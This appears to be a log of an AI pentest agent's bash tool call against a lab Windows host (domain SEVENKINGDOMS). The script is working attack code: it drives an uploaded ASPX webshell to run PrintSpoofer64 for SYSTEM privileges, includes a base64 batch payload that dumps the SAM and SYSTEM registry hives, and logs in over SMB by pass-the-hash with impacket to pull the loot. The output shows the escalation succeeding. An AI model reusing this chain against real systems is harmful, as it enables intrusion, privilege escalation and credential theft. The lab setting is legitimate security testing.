# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: printspoofer_22_run_sys_pull_e
- **Call ID**: 3G1LSHYR8pDm32OYqZBrUcEnjiQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    set +e
    mkdir -p /tmp/loot/sys_via_webshell
    cd /tmp/loot/sys_via_webshell

    # Step A: trigger.bat 已传到 22 'all' 共享, PrintSpoofer64.exe 也已传到 22 'all' 共享
    # Step B: 通过 webshell cmd /c 调 PrintSpoofer64 -c "cmd /c C:\Windows\Temp\trigger_sys.bat" 提权
    # 简化路径: PrintSpoofer 直接调 \\192.168.56.22\all\trigger_sys.bat (UNC 路径 bat 引用)
    # 但更稳: 先 webshell 写本地 bat, 再 PrintSpoofer -c 调它

    python3 - <<'PY'
    import urllib.request, urllib.parse, time
    url = 'http://192.168.56.22/upload/cmd_smb.aspx'
    def ws(cmd, timeout=30):
        qs = urllib.parse.urlencode({'c': cmd})
        try:
            with urllib.request.urlopen(f'{url}?{qs}', timeout=timeout) as r:
                return r.read().decode('utf-8','replace')
        except Exception as e:
            return f'ERR: {e}'

    # 1) 先 webshell 创建本地 trigger bat (因为 PrintSpoofer 需要 cmd /c 调一个本地 bat)
    # 简化: 直接用 certutil 解 base64 写文件
    b64 = 'QGF0IG9mZgp3aG9hbWkgPiBDOlxldmlkZW5jZV8yMl9zeXNcd2hvYW1pLnR4dCAyPiYxCmhvc3RuYW1lID4+IEM6XGV2aWRlbmNlXzIyX3N5c1x3aG9hbWkuKHR4dAplY2hvIC0tLSA+PiBDOlxldmlkZW5jZV8yMl9zeXNcd2hvYW1pLnR4dAp3aG9hbWkgL2dyb3VwcyA+IEM6XGV2aWRlbmNlXzIyX3N5c1xncm91cHMudHh0IDI+JjEgd2hvYW1pIC9wcml2ID4gQzpcZXZpZGVuY2VfMjJfc3lzXHByaXYudHh0IDI+JjEgd2hvYW1pIC91c2VyID4gQzpcZXZpZGVuY2VfMjJfc3lzXHVzZXIudHh0IDI+JjEgaXBjb25maWcgL2FsbCA+IEM6XGV2aWRlbmNlXzIyX3N5c1xpcGNvbmZpZy50eHQgMj4mMSBuZXQgdXNlciA+IEM6XGV2aWRlbmNlXzIyX3N5c1xuZXRfdXNlci50eHQgMj4mMSBuZXQgbG9jYWxncm91cCBBZG1pbmlzdHJhdG9ycyA+IEM6XGV2aWRlbmNlXzIyX3N5c1xsb2NhbF9hZG1pbnMudHh0IDI+JjEgdGFza2xpc3QgL1NWQyA+IEM6XGV2aWRlbmNlXzIyX3N5c1x0YXNrbGlzdF9zdmMudHh0IDI+JjEgc2MgcXVlcnkgdHlwZT1zZXJ2aWNlIHN0YXRlPWFsbCA+IEM6XGV2aWRlbmNlXzIyX3N5c1xzY19xdWVyeS50eHQgMj4mMSByZWcgc2F2ZSBITExNXFNBTSBDOlxldmlkZW5jZV8yMl9zeXNcc2FtLnNhdmUgL3kgPiBDOlxldmlkZW5jZV8yMl9zeXNccmVnc2F2ZS5sb2cgMj4mMSByZWcgc2F2ZSBIS0xNX1NZU1RFTQ=='
    # 上面的 base64 是 trigger_sys.bat 的内容, 但转义容易出错
    # 改方案: 走 SMB 'all' 共享 putFile 写 trigger_sys.bat (已 OK, 982B), 然后 PrintSpoofer64 -c "cmd /c \\192.168.56.22\all\trigger_sys.bat"
    # 但 UNC 路径需要 NETWORK SERVICE 权限, 服务账户是 SYSTEM 应该 OK

    # 直接走 UNC 路径触发
    out = ws('cmd /c \\\\192.168.56.22\\all\\PrintSpoofer64.exe -c "cmd /c \\\\192.168.56.22\\all\\trigger_sys.bat"', timeout=60)
    print('PrintSpoofer trigger (UNC path):', flush=True)
    print(out[:2000], flush=True)

    # 等 bat 跑完
    time.sleep(20)
    print('Wait 20s done', flush=True)
    PY

    echo '=== Step C: pull evidence via SMB ==='
    python3 - <<'PY'
    import sys, os, hashlib, io
    sys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')
    nt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()
    from impacket.smbconnection import SMBConnection

    OUT = '/tmp/loot/sys_via_webshell'
    c = SMBConnection('192.168.56.22','192.168.56.22',sess_port=445,timeout=15)
    c.login('vagrant','',nthash=nt,domain='SEVENKINGDOMS')
    print('SMB login OK', flush=True)

    evidence_files = ['whoami.txt','groups.txt','priv.txt','user.txt','ipconfig.txt','net_user.txt','local_admins.txt','tasklist_svc.txt','sc_query.txt','regsave.log','sam.save','system.save','security.save','web.config','Default.aspx']

    # 22 C$ 不可列不可读 (已验证), 但 'all' 共享可读; trigger 写到 C:\evidence_22_sys
    # 试 'all' 共享和 C$ 共享两种方式拉
    for fn in evidence_files:
        for src in [('C$', f'evidence_22_sys\\{fn}'), ('all', f'{fn}')]:
            share, path = src
            try:
                buf = io.BytesIO()
                c.getFile(share, path, buf.write)
                data = buf.getvalue()
                if data and len(data) > 0:
                    fp = f'{OUT}/22_{fn}'
                    with open(fp, 'wb') as f:
                        f.write(data)
                    kind = '(hive/bin)' if fn.endswith('.save') or fn == 'web.config' or fn == 'Default.aspx' else '(txt)'
                    print(f'  {share}\\{path}: {len(data)}B {kind}', flush=True)
                    break
            except Exception as e:
                pass
    c.logoff()
    PY

    echo '--- files ---'
    ls -la /tmp/loot/sys_via_webshell/ 2>&1
shell: ""
timeout: 180
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 180 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1444886316.sh
[info] Stdout(stream):
PrintSpoofer trigger (UNC path):
<pre>[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
</pre>

[info] Stdout(stream):
Wait 20s done
=== Step C: pull evidence via SMB ===
SMB login OK
--- files ---
total 36
drwxrwxrwx  2 root root  4096 7月   4 11:00 .
drwxrwxrwx 28 root root  4096 7月   4 11:00 ..
-rw-rw-rw-  1 root root 27136 7月   4 11:00 PrintSpoofer64.exe

[info] Execution completed in 20s
``````````

## STDERR

(empty)
